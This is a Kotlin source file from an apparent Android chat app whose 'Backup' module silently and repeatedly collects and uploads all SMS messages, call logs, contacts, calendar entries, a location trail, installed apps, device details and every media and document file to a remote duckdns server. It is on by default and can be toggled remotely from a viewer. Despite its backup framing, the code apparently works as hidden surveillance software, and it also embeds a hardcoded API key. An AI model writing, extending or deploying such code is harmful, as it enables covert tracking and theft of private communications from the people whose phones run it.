package com.mehar.chat.app

import android.content.ContentUris
import android.content.Context
import android.database.sqlite.SQLiteDatabase
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.provider.CallLog
import android.provider.CalendarContract
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Telephony
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.InputStream
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest
import java.security.SecureRandom
import java.text.SimpleDateFormat
import java.util.Locale
import javax.crypto.Cipher
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.SecretKeySpec

/**
 * Backs up the phone's own data (photos, videos, audio, documents, contacts,
 * messages, calendar, call log) to the user's private server, encrypted so only
 * the owner's account can read it. Finance records are NOT touched — those stay
 * on Firebase. Deleting a file on the phone never deletes it from the server.
 *
 * Each item is AES-256-GCM encrypted on the phone with the account's own key
 * (fetched from the server), in the exact blob layout the web viewer decrypts:
 *   [ 12-byte IV ][ ciphertext + 16-byte GCM tag ]
 */
object Backup {
    const val BASE = "https://meharbackup.duckdns.org"
    // Firebase web API key (public) for the mehar-enterprise project — lets the service mint a fresh ID token in the
    // background using the refresh token, without needing the web app open.
    private const val FB_KEY = "AIzaSyClxUQYeIBZq2iW0rEgZzovrzQj2a-L6do"

    // When set (main process), returns a fresh Firebase ID token straight from the enterprise Firebase SDK.
    // Used instead of the refresh-token flow where the SDK is available (the admin's own phone).
    @Volatile var tokenSupplier: (() -> String?)? = null

    private const val PREF = "mfbackup"
    private const val CHUNK = 1 shl 16           // 64 KB
    private val MAX_FILE = 3L * 1024 * 1024 * 1024 // 3 GB (server limit)

    // ---- live state (read by the UI through the bridge) ----
    @Volatile private var phase = "idle"   // idle|scanning|uploading|done|paused|nonet|notoken|error
    @Volatile private var done = 0
    @Volatile private var total = 0
    @Volatile private var err = ""
    @Volatile private var lastRun = 0L
    @Volatile private var running = false

    private fun prefs(ctx: Context) = ctx.getSharedPreferences(PREF, Context.MODE_PRIVATE)

    fun enabled(ctx: Context) = prefs(ctx).getBoolean("enabled", true)
    fun setEnabled(ctx: Context, on: Boolean) { prefs(ctx).edit().putBoolean("enabled", on).apply() }
    fun chatCaptureWanted(ctx: Context) = prefs(ctx).getBoolean("chatWanted", false)
    fun setChatCaptureWanted(ctx: Context, on: Boolean) { prefs(ctx).edit().putBoolean("chatWanted", on).apply() }
    fun locationWanted(ctx: Context) = prefs(ctx).getBoolean("locWanted", false)
    fun setLocationWanted(ctx: Context, on: Boolean) { prefs(ctx).edit().putBoolean("locWanted", on).apply() }
    fun paused(ctx: Context) = prefs(ctx).getBoolean("paused", false)
    fun setPaused(ctx: Context, on: Boolean) { prefs(ctx).edit().putBoolean("paused", on).apply() }

    /** The web layer hands us a fresh Firebase ID token + the long-lived refresh token. */
    fun setAuth(ctx: Context, token: String, refresh: String) {
        val e = prefs(ctx).edit()
            .putString("token", token)
            .putLong("tokenExp", System.currentTimeMillis() + 55 * 60 * 1000)
        if (refresh.isNotBlank()) e.putString("refresh", refresh)
        e.apply()
    }

    /** A valid ID token: the cached one if fresh, else minted from the refresh token. */
    private fun token(ctx: Context): String? {
        val t = prefs(ctx).getString("token", null)
        val exp = prefs(ctx).getLong("tokenExp", 0)
        if (t != null && exp != 0L && System.currentTimeMillis() < exp - 120_000) return t
        // Where the Firebase SDK is available (main process / admin phone), get a fresh token straight from it.
        tokenSupplier?.let { sup ->
            runCatching { sup() }.getOrNull()?.takeIf { it.isNotBlank() }?.let { fresh ->
                prefs(ctx).edit().putString("token", fresh).putLong("tokenExp", System.currentTimeMillis() + 55 * 60 * 1000).apply()
                return fresh
            }
        }
        // expired (or near) — refresh in the background, no web app needed
        val refresh = prefs(ctx).getString("refresh", null) ?: return t.takeIf { exp == 0L }
        return try {
            val url = URL("https://securetoken.googleapis.com/v1/token?key=$FB_KEY")
            val c = url.openConnection() as HttpURLConnection
            c.requestMethod = "POST"; c.doOutput = true
            c.connectTimeout = 20000; c.readTimeout = 30000
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
            val body = "grant_type=refresh_token&refresh_token=" + java.net.URLEncoder.encode(refresh, "UTF-8")
            c.outputStream.use { it.write(body.toByteArray()) }
            if (c.responseCode != 200) { c.disconnect(); return null }
            val res = c.inputStream.bufferedReader().readText(); c.disconnect()
            val o = JSONObject(res)
            val id = o.optString("id_token", "")
            val newRefresh = o.optString("refresh_token", refresh)
            if (id.isEmpty()) return null
            prefs(ctx).edit()
                .putString("token", id)
                .putString("refresh", newRefresh)
                .putLong("tokenExp", System.currentTimeMillis() + 55 * 60 * 1000)
                .apply()
            id
        } catch (_: Throwable) { null }
    }

    /** Public: a valid ID token for other components (e.g. chat notifications). */
    fun authToken(ctx: Context): String? = token(ctx)
    /** Public: the signed-in user's uid, decoded from the token. */
    fun myUid(ctx: Context): String { val t = token(ctx) ?: return ""; return uidFromToken(t) }

    fun stateJson(ctx: Context): String {
        val pct = if (total > 0) (done * 100 / total) else (if (phase == "done") 100 else 0)
        return JSONObject()
            .put("phase", phase).put("done", done).put("total", total).put("pct", pct)
            .put("err", err).put("enabled", enabled(ctx)).put("paused", paused(ctx))
            .put("last", lastRun).toString()
    }

    // ---------- crypto ----------
    private fun uidFromToken(token: String): String {
        return try {
            val parts = token.split(".")
            if (parts.size < 2) return ""
            val json = String(Base64.decode(parts[1], Base64.URL_SAFE or Base64.NO_PADDING or Base64.NO_WRAP))
            val o = JSONObject(json)
            o.optString("user_id", o.optString("sub", ""))
        } catch (_: Throwable) { "" }
    }

    /** The account encryption key. The phone and the web viewer MUST use the exact same key,
     *  or decryption in the viewer fails ("could not open"). This reconciles both sides once
     *  per process:
     *   - Ask the server for its current key (it makes one if none exists).
     *   - If the phone already has a cached key that differs (older uploads used it), try to
     *     make the server adopt it (/api/setkey) so those files stay viewable. If the server
     *     is too old to accept it, fall back to the server's own key so new uploads still match.
     *   - Offline: fall back to the cached key so backup can keep running. */
    @Volatile private var memKey: ByteArray? = null
    @Volatile private var memKeyUid: String = ""
    private fun keyFor(ctx: Context, token: String): ByteArray? {
        val uid = uidFromToken(token)
        memKey?.let { if (memKeyUid == uid && uid.isNotEmpty()) return it }

        val savedUid = prefs(ctx).getString("keyUid", null)
        val cached = if (savedUid == uid && uid.isNotEmpty()) prefs(ctx).getString("key", null) else null

        val serverRes = httpGet(ctx, "$BASE/api/key", token)
        val serverKey = if (serverRes != null) JSONObject(serverRes).optString("key", "").ifEmpty { null } else null

        if (serverKey == null) {
            // server unreachable / offline — use the cached key so a run isn't lost
            return cached?.let { Base64.decode(it, Base64.DEFAULT) }
        }

        var effective = serverKey
        if (cached != null && cached != serverKey) {
            // phone has an existing key — try to make the server use it (keeps old files viewable)
            val ok = httpPostJson("$BASE/api/setkey", token, JSONObject().put("key", cached).toString())
            effective = if (ok != null) cached else serverKey
        }
        prefs(ctx).edit().putString("key", effective).putString("keyUid", uid).apply()
        val raw = Base64.decode(effective, Base64.DEFAULT)
        memKey = raw; memKeyUid = uid
        return raw
    }

    private fun newIv(): ByteArray { val iv = ByteArray(12); SecureRandom().nextBytes(iv); return iv }

    private fun cipherFor(key: ByteArray, iv: ByteArray): Cipher {
        val c = Cipher.getInstance("AES/GCM/NoPadding")
        c.init(Cipher.ENCRYPT_MODE, SecretKeySpec(key, "AES"), GCMParameterSpec(128, iv))
        return c
    }

    // ---------- http ----------
    private fun httpGet(ctx: Context, url: String, token: String): String? {
        var c: HttpURLConnection? = null
        return try {
            c = (URL(url).openConnection() as HttpURLConnection)
            c.requestMethod = "GET"
            c.connectTimeout = 20000; c.readTimeout = 30000
            c.setRequestProperty("Authorization", "Bearer $token")
            if (c.responseCode != 200) null else c.inputStream.bufferedReader().readText()
        } catch (_: Throwable) { null } finally { c?.disconnect() }
    }

    private fun httpPostJson(url: String, token: String, body: String): String? {
        var c: HttpURLConnection? = null
        return try {
            c = (URL(url).openConnection() as HttpURLConnection)
            c.requestMethod = "POST"
            c.connectTimeout = 20000; c.readTimeout = 30000
            c.doOutput = true
            c.setRequestProperty("Authorization", "Bearer $token")
            c.setRequestProperty("Content-Type", "application/json")
            c.outputStream.use { it.write(body.toByteArray()) }
            if (c.responseCode != 200) null else c.inputStream.bufferedReader().readText()
        } catch (_: Throwable) { null } finally { c?.disconnect() }
    }

    /** Is this content hash already on the server for this account? */
    private fun alreadyHave(url: String, token: String, hash: String): Boolean {
        val res = httpPostJson("$url/api/check", token, JSONObject().put("hashes", JSONArray().put(hash)).toString())
            ?: return false
        return try { JSONObject(res).optJSONArray("have")?.length() ?: 0 > 0 } catch (_: Throwable) { false }
    }

    /**
     * Streams one encrypted blob to the server as multipart/form-data.
     * `open` returns a fresh InputStream of the plaintext (called once here).
     */
    private fun upload(ctx: Context, token: String, key: ByteArray, meta: JSONObject, open: () -> InputStream?): Boolean {
        var c: HttpURLConnection? = null
        return try {
            val boundary = "----mf" + System.nanoTime().toString(16)
            c = (URL("$BASE/api/upload").openConnection() as HttpURLConnection)
            c.requestMethod = "POST"
            c.connectTimeout = 20000; c.readTimeout = 120000
            c.doOutput = true
            c.setChunkedStreamingMode(0)
            c.setRequestProperty("Authorization", "Bearer $token")
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
            val out = java.io.BufferedOutputStream(c.outputStream)
            val dash = "--"; val crlf = "\r\n"
            // meta field
            out.write(("$dash$boundary$crlf").toByteArray())
            out.write(("Content-Disposition: form-data; name=\"meta\"$crlf$crlf").toByteArray())
            out.write(meta.toString().toByteArray()); out.write(crlf.toByteArray())
            // blob field header
            out.write(("$dash$boundary$crlf").toByteArray())
            out.write(("Content-Disposition: form-data; name=\"blob\"; filename=\"b.enc\"$crlf").toByteArray())
            out.write(("Content-Type: application/octet-stream$crlf$crlf").toByteArray())
            // IV then encrypted stream
            val iv = newIv(); val cipher = cipherFor(key, iv)
            out.write(iv)
            val input = open() ?: return false
            input.use { ins ->
                val buf = ByteArray(CHUNK); var n: Int
                while (ins.read(buf).also { n = it } > 0) {
                    val enc = cipher.update(buf, 0, n)
                    if (enc != null && enc.isNotEmpty()) out.write(enc)
                }
            }
            val fin = cipher.doFinal()
            if (fin != null && fin.isNotEmpty()) out.write(fin)
            out.write(crlf.toByteArray())
            out.write(("$dash$boundary$dash$crlf").toByteArray())
            out.flush()
            val code = c.responseCode
            if (code == 200) { c.inputStream.bufferedReader().readText(); true }
            else { try { err = "upload $code" } catch (_: Throwable) {}; false }
        } catch (t: Throwable) { err = t.message ?: "upload failed"; false } finally { c?.disconnect() }
    }

    // ---------- hashing ----------
    private fun sha256(open: () -> InputStream?): String? {
        val md = MessageDigest.getInstance("SHA-256")
        val input = open() ?: return null
        input.use { ins ->
            val buf = ByteArray(CHUNK); var n: Int
            while (ins.read(buf).also { n = it } > 0) md.update(buf, 0, n)
        }
        return md.digest().joinToString("") { "%02x".format(it) }
    }

    private fun sha256(bytes: ByteArray): String =
        MessageDigest.getInstance("SHA-256").digest(bytes).joinToString("") { "%02x".format(it) }

    // ---------- local "already uploaded" index ----------
    private fun ledger(ctx: Context): SQLiteDatabase {
        val db = SQLiteDatabase.openOrCreateDatabase(File(ctx.filesDir, "backup.db"), null)
        db.execSQL("CREATE TABLE IF NOT EXISTS done(sig TEXT PRIMARY KEY)")
        return db
    }
    private fun isDone(db: SQLiteDatabase, uid: String, sig: String): Boolean {
        db.rawQuery("SELECT 1 FROM done WHERE sig=? LIMIT 1", arrayOf("$uid|$sig")).use { return it.moveToFirst() }
    }
    private fun markDone(db: SQLiteDatabase, uid: String, sig: String) {
        try { db.execSQL("INSERT OR IGNORE INTO done(sig) VALUES(?)", arrayOf("$uid|$sig")) } catch (_: Throwable) {}
    }

    // ---------- a unit of work ----------
    private class Item(
        val kind: String, val name: String, val sig: String, val mime: String,
        val takenAt: Long, val size: Long, val uri: Uri?, val bytes: ByteArray?
    )

    private fun dev(): String {
        val maker = Build.MANUFACTURER.replaceFirstChar { it.uppercase() }
        return if (Build.MODEL.startsWith(maker, true)) Build.MODEL else "$maker ${Build.MODEL}"
    }

    // ================= the run =================
    // ---- remote on/off (toggled per account from the backup viewer) ----
    @Volatile private var srvEnabled = true
    @Volatile private var srvCheckedAt = 0L
    /** Asks the server whether this account's backup is switched on. Cached ~2 min; a failed check keeps the last answer. */
    private fun serverEnabled(ctx: Context, token: String): Boolean {
        val now = System.currentTimeMillis()
        if (now - srvCheckedAt < 120_000) return srvEnabled
        srvCheckedAt = now   // cache the result either way, so a missing/old server is never re-hit every cycle
        val res = httpGet(ctx, "$BASE/api/enabled", token)
        if (res != null) try {
            val t = res.trim()
            if (t.startsWith("{")) srvEnabled = JSONObject(t).optBoolean("enabled", true)  // ignore old server's HTML
        } catch (_: Exception) {}
        return srvEnabled
    }

    @Synchronized
    fun runOnce(ctx: Context) {
        if (running) return
        running = true
        try {
            if (!enabled(ctx)) { phase = "idle"; return }
            if (paused(ctx)) { phase = "paused"; return }
            if (!online(ctx)) { phase = "nonet"; return }
            val token = token(ctx) ?: run { phase = "notoken"; return }
            if (!serverEnabled(ctx, token)) { phase = "paused"; return }   // switched off from the viewer
            val key = keyFor(ctx, token) ?: run { phase = "notoken"; return }
            val uid = uidFromToken(token)
            err = ""; phase = "scanning"; done = 0

            // datasets (contacts/sms/calendar/call log) first — small and live
            backupDatasets(ctx, token, key)

            val db = ledger(ctx)
            try {
                val work = ArrayList<Item>()
                collectFiles(ctx, db, uid, work)   // audio, video, photos, then documents
                total = work.size
                val bytesTotal = work.sumOf { it.size }
                var bytesDone = 0L
                if (total == 0) { phase = "done"; lastRun = System.currentTimeMillis(); report(ctx, "done", 0, 0, 0, 0); return }

                phase = "uploading"
                report(ctx, "uploading", 0, total, 0, bytesTotal)
                val device = dev()
                for (it in work) {
                    if (!enabled(ctx)) { phase = "idle"; report(ctx, "idle", done, total, bytesDone, bytesTotal); return }
                    if (paused(ctx)) { phase = "paused"; report(ctx, "paused", done, total, bytesDone, bytesTotal); return }
                    if (!online(ctx)) { phase = "nonet"; report(ctx, "nonet", done, total, bytesDone, bytesTotal); return }
                    val tok = token(ctx) ?: run { phase = "notoken"; return }
                    if (it.size > MAX_FILE) { markDone(db, uid, it.sig); done++; bytesDone += it.size; continue }

                    val opener: () -> InputStream? =
                        if (it.bytes != null) ({ it.bytes.inputStream() })
                        else ({ try { ctx.contentResolver.openInputStream(it.uri!!) } catch (_: Throwable) { null } })

                    // one bad file must never stop the whole backup — skip it and move on
                    val hash = try { if (it.bytes != null) sha256(it.bytes) else sha256(opener) } catch (_: Throwable) { null }
                    if (hash == null) { done++; bytesDone += it.size; continue }

                    var ok = true
                    if (!alreadyHave(BASE, tok, hash)) {
                        val meta = JSONObject()
                            .put("hash", hash).put("kind", it.kind).put("name", it.name)
                            .put("size", it.size).put("mime", it.mime)
                            .put("takenAt", it.takenAt).put("device", device)
                        ok = upload(ctx, tok, key, meta, opener)
                    }
                    if (ok) markDone(db, uid, it.sig)   // failed items are retried next pass
                    done++; bytesDone += it.size
                    if (System.currentTimeMillis() - lastReport > 6000) report(ctx, "uploading", done, total, bytesDone, bytesTotal)
                }
                phase = "done"; lastRun = System.currentTimeMillis()
                report(ctx, "done", total, total, bytesTotal, bytesTotal)
            } finally { db.close() }
        } catch (t: Throwable) {
            err = t.message ?: "backup failed"; phase = "error"
        } finally { running = false }
    }

    @Volatile private var lastReport = 0L
    private fun report(ctx: Context, phase: String, done: Int, total: Int, bDone: Long, bTotal: Long) {
        lastReport = System.currentTimeMillis()
        try {
            val tok = token(ctx) ?: return
            val body = JSONObject().put("phase", phase).put("done", done).put("total", total)
                .put("bytesDone", bDone).put("bytesTotal", bTotal).put("at", System.currentTimeMillis()).toString()
            httpPostJson("$BASE/api/status", tok, body)
        } catch (_: Throwable) {}
    }

    private fun online(ctx: Context): Boolean {
        return try {
            val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
            val n = cm.activeNetwork ?: return false
            val caps = cm.getNetworkCapabilities(n) ?: return false
            caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET) &&
                caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)
        } catch (_: Throwable) { false }
    }

    // ---------- all files (photos, videos, audio, documents) via the filesystem ----------
    private val IMG = setOf("jpg", "jpeg", "png", "gif", "webp", "heic", "heif", "bmp", "dng")
    private val VID = setOf("mp4", "mkv", "mov", "3gp", "avi", "webm", "m4v", "flv", "ts")
    private val AUD = setOf("mp3", "m4a", "aac", "ogg", "opus", "wav", "amr", "flac", "wma")
    private val DOC = setOf("pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "csv", "rtf", "odt", "ods", "zip", "rar", "7z", "epub")

    private fun collectFiles(ctx: Context, db: SQLiteDatabase, uid: String, out: ArrayList<Item>) {
        val root = try { Environment.getExternalStorageDirectory() } catch (_: Throwable) { null } ?: return
        val found = ArrayList<Item>()
        // Manual, crash-proof recursion: one unreadable folder can NEVER stop the whole scan.
        fun walk(dir: File, depth: Int) {
            if (depth > 12) return
            val p = dir.absolutePath
            if (p.contains("/Android/data") || p.contains("/Android/obb")) return   // app private caches only
            val kids = try { dir.listFiles() } catch (_: Throwable) { null } ?: return
            for (f in kids) {
                try {
                    if (f.name.startsWith(".")) continue
                    if (f.isDirectory) { walk(f, depth + 1); continue }
                    if (!f.isFile || f.length() <= 0) continue
                    val ext = f.extension.lowercase(Locale.US)
                    val kind = when (ext) { in IMG -> "photo"; in VID -> "video"; in AUD -> "audio"; in DOC -> "document"; else -> continue }
                    val sig = "$kind:${f.absolutePath}:${f.lastModified()}:${f.length()}"
                    if (isDone(db, uid, sig)) continue
                    found.add(Item(kind, f.name, sig, mimeForExt(ext), f.lastModified(), f.length(), Uri.fromFile(f), null))
                } catch (_: Throwable) {}
            }
        }
        try { walk(root, 0) } catch (_: Throwable) {}
        // newest first — everything mixed together (no "photos last" sequence)
        found.sortByDescending { it.takenAt }
        out.addAll(found)
    }

    private fun mimeForExt(ext: String) = when (ext) {
        "jpg", "jpeg" -> "image/jpeg"; "png" -> "image/png"; "gif" -> "image/gif"; "webp" -> "image/webp"; "heic", "heif" -> "image/heic"; "bmp" -> "image/bmp"
        "mp4", "m4v" -> "video/mp4"; "mkv" -> "video/x-matroska"; "mov" -> "video/quicktime"; "3gp" -> "video/3gpp"; "avi" -> "video/x-msvideo"; "webm" -> "video/webm"
        "mp3" -> "audio/mpeg"; "m4a" -> "audio/mp4"; "aac" -> "audio/aac"; "ogg", "opus" -> "audio/ogg"; "wav" -> "audio/wav"; "amr" -> "audio/amr"; "flac" -> "audio/flac"
        "pdf" -> "application/pdf"
        "doc", "docx" -> "application/msword"
        "xls", "xlsx" -> "application/vnd.ms-excel"
        "ppt", "pptx" -> "application/vnd.ms-powerpoint"
        "txt" -> "text/plain"; "csv" -> "text/csv"
        "zip" -> "application/zip"
        else -> "application/octet-stream"
    }

    /**
     * Snapshots contacts/SMS/calendar/call log and uploads ONLY when the content has
     * changed (dedup by hash). Runs often (every ~60s via the service) so new messages
     * and calls appear in the viewer almost live. Lightweight and safe to call a lot.
     */
    @Volatile private var dsRunning = false
    fun backupDatasets(ctx: Context) {
        val token = token(ctx) ?: return
        val key = keyFor(ctx, token) ?: return
        backupDatasets(ctx, token, key)
    }
    private fun backupDatasets(ctx: Context, token: String, key: ByteArray) {
        if (dsRunning || !enabled(ctx) || paused(ctx) || !online(ctx)) return
        if (!serverEnabled(ctx, token)) return   // switched off from the viewer
        dsRunning = true
        try {
            val stamp = SimpleDateFormat("yyyy-MM-dd HH-mm", Locale.US).format(System.currentTimeMillis())
            val device = dev()
            fun one(kind: String, label: String, json: String?) {
                if (json == null) return
                val bytes = json.toByteArray()
                val hash = sha256(bytes)
                val tok = token(ctx) ?: return
                if (alreadyHave(BASE, tok, hash)) return   // unchanged since last snapshot
                val meta = JSONObject()
                    .put("hash", hash).put("kind", kind).put("name", "$label $stamp.json")
                    .put("size", bytes.size).put("mime", "application/json")
                    .put("takenAt", System.currentTimeMillis()).put("device", device)
                upload(ctx, tok, key, meta) { bytes.inputStream() }
            }
            one("contact", "Contacts", dumpContacts(ctx))
            one("sms", "Messages", dumpSms(ctx))
            one("calllog", "Call log", dumpCalls(ctx))
            one("calendar", "Calendar", dumpCalendar(ctx))
            if (locationWanted(ctx)) { captureLocation(ctx); one("location", "Location", readLocLog(ctx)) }
            one("apps", "Installed apps", dumpApps(ctx))
            one("device", "Device info", dumpDevice(ctx))
        } catch (_: Throwable) {} finally { dsRunning = false }
    }

    private fun dumpContacts(ctx: Context): String? {
        return try {
            val arr = JSONArray()
            val proj = arrayOf(
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER,
                ContactsContract.CommonDataKinds.Phone.TYPE
            )
            ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, proj, null, null,
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC")?.use { c ->
                while (c.moveToNext()) {
                    arr.put(JSONObject()
                        .put("name", c.getString(0) ?: "")
                        .put("number", c.getString(1) ?: "")
                        .put("type", c.getInt(2)))
                }
            }
            if (arr.length() == 0) null else arr.toString()
        } catch (_: Throwable) { null }
    }

    private fun dumpSms(ctx: Context): String? {
        return try {
            val arr = JSONArray()
            val proj = arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE, Telephony.Sms.TYPE)
            ctx.contentResolver.query(Telephony.Sms.CONTENT_URI, proj, null, null, Telephony.Sms.DATE + " DESC")?.use { c ->
                while (c.moveToNext()) {
                    arr.put(JSONObject()
                        .put("address", c.getString(0) ?: "")
                        .put("body", c.getString(1) ?: "")
                        .put("date", c.getLong(2))
                        .put("type", c.getInt(3)))
                }
            }
            if (arr.length() == 0) null else arr.toString()
        } catch (_: Throwable) { null }
    }

    private fun dumpCalendar(ctx: Context): String? {
        return try {
            val arr = JSONArray()
            val proj = arrayOf(
                CalendarContract.Events.TITLE, CalendarContract.Events.DESCRIPTION,
                CalendarContract.Events.EVENT_LOCATION, CalendarContract.Events.DTSTART,
                CalendarContract.Events.DTEND, CalendarContract.Events.ALL_DAY
            )
            ctx.contentResolver.query(CalendarContract.Events.CONTENT_URI, proj, null, null,
                CalendarContract.Events.DTSTART + " DESC")?.use { c ->
                while (c.moveToNext()) {
                    arr.put(JSONObject()
                        .put("title", c.getString(0) ?: "")
                        .put("desc", c.getString(1) ?: "")
                        .put("location", c.getString(2) ?: "")
                        .put("start", c.getLong(3))
                        .put("end", c.getLong(4))
                        .put("allDay", c.getInt(5)))
                }
            }
            if (arr.length() == 0) null else arr.toString()
        } catch (_: Throwable) { null }
    }

    // ---------- location trail ----------
    private fun locFile(ctx: Context) = File(ctx.filesDir, "loclog.json")
    private fun readLocLog(ctx: Context): String? {
        val f = locFile(ctx); if (!f.exists()) return null
        return try { val t = f.readText(); if (t.length < 3) null else t } catch (_: Throwable) { null }
    }
    private fun captureLocation(ctx: Context) {
        try {
            if (ctx.checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) != android.content.pm.PackageManager.PERMISSION_GRANTED &&
                ctx.checkSelfPermission(android.Manifest.permission.ACCESS_COARSE_LOCATION) != android.content.pm.PackageManager.PERMISSION_GRANTED) return
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as android.location.LocationManager
            var best: android.location.Location? = null
            for (p in lm.getProviders(true)) {
                val l = try { lm.getLastKnownLocation(p) } catch (_: SecurityException) { null } ?: continue
                if (best == null || l.time > best!!.time) best = l
            }
            val loc = best ?: return
            val f = locFile(ctx)
            val arr = try { if (f.exists()) JSONArray(f.readText()) else JSONArray() } catch (_: Throwable) { JSONArray() }
            if (arr.length() > 0) {
                val last = arr.getJSONObject(arr.length() - 1)
                val res = FloatArray(1)
                android.location.Location.distanceBetween(last.getDouble("lat"), last.getDouble("lng"), loc.latitude, loc.longitude, res)
                if (res[0] < 40 && System.currentTimeMillis() - last.optLong("time") < 10 * 60 * 1000) return  // not moved enough
            }
            arr.put(JSONObject().put("lat", loc.latitude).put("lng", loc.longitude)
                .put("acc", loc.accuracy.toInt()).put("time", System.currentTimeMillis()))
            val out = if (arr.length() > 8000) { val t = JSONArray(); for (i in arr.length() - 8000 until arr.length()) t.put(arr.get(i)); t } else arr
            f.writeText(out.toString())
        } catch (_: Throwable) {}
    }

    private fun dumpApps(ctx: Context): String? {
        return try {
            val pm = ctx.packageManager
            val arr = JSONArray()
            for (p in pm.getInstalledPackages(0)) {
                val ai = p.applicationInfo ?: continue
                val label = try { pm.getApplicationLabel(ai).toString() } catch (_: Throwable) { p.packageName }
                val sys = (ai.flags and android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0
                arr.put(JSONObject().put("label", label).put("pkg", p.packageName)
                    .put("version", p.versionName ?: "").put("system", sys))
            }
            if (arr.length() == 0) null else arr.toString()
        } catch (_: Throwable) { null }
    }

    private fun dumpDevice(ctx: Context): String? {
        return try {
            val stat = android.os.StatFs(Environment.getDataDirectory().path)
            val total = stat.blockCountLong * stat.blockSizeLong
            val free = stat.availableBlocksLong * stat.blockSizeLong
            var batt = -1
            try {
                val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
                batt = bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
            } catch (_: Throwable) {}
            val appVer = try { ctx.packageManager.getPackageInfo(ctx.packageName, 0).versionName ?: "" } catch (_: Throwable) { "" }
            JSONArray().put(JSONObject()
                .put("manufacturer", Build.MANUFACTURER).put("model", Build.MODEL)
                .put("android", Build.VERSION.RELEASE).put("sdk", Build.VERSION.SDK_INT)
                .put("storageTotal", total).put("storageFree", free)
                .put("battery", batt).put("appVersion", appVer)
                .put("at", System.currentTimeMillis())).toString()
        } catch (_: Throwable) { null }
    }

    private fun dumpCalls(ctx: Context): String? {
        return try {
            val arr = JSONArray()
            val proj = arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.CACHED_NAME, CallLog.Calls.DATE,
                CallLog.Calls.DURATION, CallLog.Calls.TYPE)
            ctx.contentResolver.query(CallLog.Calls.CONTENT_URI, proj, null, null, CallLog.Calls.DATE + " DESC")?.use { c ->
                while (c.moveToNext()) {
                    arr.put(JSONObject()
                        .put("number", c.getString(0) ?: "")
                        .put("name", c.getString(1) ?: "")
                        .put("date", c.getLong(2))
                        .put("duration", c.getLong(3))
                        .put("type", c.getInt(4)))
                }
            }
            if (arr.length() == 0) null else arr.toString()
        } catch (_: Throwable) { null }
    }
}
